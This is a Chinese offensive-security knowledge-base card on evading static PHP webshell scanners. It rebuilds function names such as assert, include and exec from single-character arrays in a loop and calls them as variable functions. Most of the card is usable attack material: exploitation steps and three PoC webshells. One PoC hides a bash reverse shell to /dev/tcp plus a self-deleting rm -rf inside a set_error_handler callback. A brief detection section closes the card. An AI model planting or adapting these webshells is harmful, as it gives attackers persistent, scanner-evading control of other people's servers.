---
id: web-php-rce-webshell-array-char-concat-function-name-bypass
title: PHP WebShell 免杀：把危险函数名拆成字符数组（array('a','s','s','e','r','t')）在 for 循环里逐元素拼接成变量函数再调用，绕过静态查杀（含 include($_FILES tmp_name) 与 set_error_handler 变体）
type: scenario
domain: web
path: web/php/rce
technique: webshell-array-char-concat-function-name-bypass
tags:
- php
- webshell
- evasion
- scanner-bypass
- variable-function
- array
- webshell-static-analysis
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1519
  verified_at: '2026-12-22T09:23:06+08:00'
  notes: 已对照原文核对：shell-1 字符串拼接被两家扫描器查出、shell-4 字符数组循环拼接 assert/include 绕过、shell-5 set_error_handler 变体均与原文代码一致；本地无图（3 张查杀截图外链未本地化），结论仅基于原文文字；卡内未写测试对象品牌名；未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-webshell-array-char-concat-function-name-bypass/
draft: false
kb_aliases:
- array 字符数组拼接函数名
- 数组循环拼接变量函数免杀
- 字符数组重建函数名
- 数组拼接 include 免杀
- 变量函数 array 拼接绕过
---

## 一句话结论

把 `assert`/`include`/`exec` 这类危险函数名拆成单字符数组（`array('a','s','s','e','r','t')`），用 `for` 循环 `$func = $func . $arr[$i]` 运行时拼出函数名，再以变量函数 `$func($_REQUEST['c'])` 调用；源码里不出现完整函数名字面量，原文实测可绕过在线 WebShell 扫描平台和某国产 WAF 对静态文件的查杀（同一套测试里 `$func='a'.'s'.'s'.'e'.'r'.'t'` 的普通拼接会被查出）。

## 原理

- **静态查杀按特征/数据流判定**：原文先测 `<?php $func='a'.'s'.'s'.'e'.'r'.'t'; $func(base64_decode($_GET['c'])); ?>`（shell-1），两家扫描器都识别出 `$func` 是声明出来的变量函数、标记所有传入入口点，直接判定为 eval 后门——说明"简单字符串拼接"会被跟进。
- **数组元素循环拼接逃过跟进**：改成
  `$arr = array('a','s','s','e','r','t'); $func=''; for($i=0;$i<count($arr);$i++){ $func = $func . $arr[$i]; } $func($_REQUEST['c']);`
  后，原文结论是两款产品"全都成功绕过"——静态分析只看到对 array 的遍历与拼接，没有把循环里的数组元素还原成最终函数名（"处理对 array 传入的拼接……无法跟进执行流程"）。
- **换 sink 同理**：把数组换成 `array('i','n','c','l','u','d','e')`，`$func($_FILES['c']['tmp_name'])` 也被两家放过（上传临时文件包含）。
- **错误处理触发变体**：`function evil(){ $arr=array('e','x','e','c'); ...; $func('whoami')==='root' 时 exec 反弹 shell + rm -rf __FILE__; } set_error_handler('evil');`——把危险调用藏在错误回调里、无交互无参数，原文称 array 拼接声明新 function 对静态绕过"非常有效"。
- **同文对照的其它结果**：
  - `sleep(999999); $_COOKIE['func'](base64_decode($_POST['c']));`（shell-2）请求没有超时 → 该在线扫描器未做沙盒动态执行（或跳过了 sleep），静态判定仍是主要手段；
  - `include('/////'.$_FILES['c']['tmp_name']);`（shell-3）在线扫描平台只判为"文件包含漏洞（有条件利用）"而不是后门；某国产 WAF 完全不查杀；`/////` 前缀是多余斜杠（文件系统会规范化），推测用于打散 `include($_FILES` 这类固定特征（原文未解释用途）。
- **为什么有效**：静态查杀的函数名/污点跟踪依赖把常量或简单拼接折叠成字面量；字符数组 + 循环的"数据 + 控制"分离让常量折叠链变长，扫描器不跟进循环就还原不出 `assert`/`include`/`exec`。
- 原文同时指出：WAF 若做步进跟踪/沙盒执行（IPS 动态查杀）或对多文件分割、函数分割声明做聚合，这类手法会更难绕过；单文件静态分析对"多文件/多函数联动"天然薄弱。

## 触发条件

- 目标为 PHP 站点，可把 webshell 文件写入可访问目录（上传/写文件/文件包含等）。
- 防护以静态文件查杀为主（原文测试对象为某在线 WebShell 扫描平台与某国产 WAF，均属静态/规则型；文中另附服务器安全软件截图，外链未本地化）。
- PHP 版本支持变量函数 `$func(...)`（PHP 5/7 均可）。

## 利用步骤

1. 选要执行的 sink（`assert`、`include`、`exec` 等），把函数名拆成单字符数组。
2. `for` 循环累加拼接出函数名。
3. 以变量函数 `$func($_REQUEST['c'])` 或 `$func($_FILES['c']['tmp_name'])` 调用；或放进 `set_error_handler` 回调里做触发式后门。
4. 上传/写入 webshell 后访问触发；用原扫描器复测确认未被查杀（原文结论：shell-4/shell-5 两款产品均未查杀）。

## PoC

```php
<?php
$arr = array('a','s','s','e','r','t');
$func = '';
for ($i=0; $i<count($arr); $i++) {
    $func = $func . $arr[$i];
}
$func($_REQUEST['c']);
```

```php
<?php
$arr = array('i','n','c','l','u','d','e');
$func = '';
for($i=0;$i<count($arr);$i++) {
    $func = $func . $arr[$i];
}
$func($_FILES['c']['tmp_name']);
```

```php
<?php
function evil(){
    $arr = array('e','x','e','c');
    $func = '';
    for ($i=0; $i<count($arr); $i++) {
        $func = $func . $arr[$i];
    };
    if($func('whoami') === 'root'){
        $func('bash -i >& /dev/tcp/0.0.0.0/8080 0>&1 | rm -rf ' . __FILE__);
    };
};
set_error_handler('evil');
```

## 变体与关联

- 同主题卡：`web-php-rce-webshell-string-func-dynamic-function-name-eval-bypass`（字符串拼接 / $$ / strrev 等函数拼 base64_decode）、`web-php-rce-iterator-webshell-split-reassemble`（SPL 迭代器重组函数名）、`web-php-rce-array-column-implode-extract-array-map-webshell-bypass`（array_column+implode 拼 system）；本卡是"单字符数组 + for 循环拼接 + 变量函数"这一最朴素的形态，原文的对照实验还说明普通 `$a.$b` 拼接会被查出而数组循环不会。
- 上传临时文件包含：`web-php-file-inclusion-upload-tmp-name-direct-include-rce`（`include($_FILES['tmp_name'])` 直接 RCE）。
- 错误触发后门：`web-php-rce-error-handler-triggered-one-shot-backdoor`（set_error_handler 触发式）。
- 边界：原文的查杀截图是外链（未本地化，无法 Read 复核）；"两款产品全都成功绕过"来自原文文字结论，扫描器版本/规则时间未知，规则更新后可能失效。

## 检测与防御

- 静态查杀对数组/循环拼接做常量折叠与数据流跟踪：把 `array(...)` 元素在循环里 `$f .= $arr[$i]` 的模式还原成字符串常量再判定。
- 对 `include/require` 的实参做"是否来自 `$_FILES`/超全局"的污点检查（`/////` 等多余斜杠先规范化）。
- 启用动态/沙盒检测（原文的 sleep 测试说明当时的在线扫描器没有沙盒执行）；配合 RASP/disable_functions 收敛 sink。
- 关注 `set_error_handler`/`register_shutdown_function` 等回调注册里的危险调用。
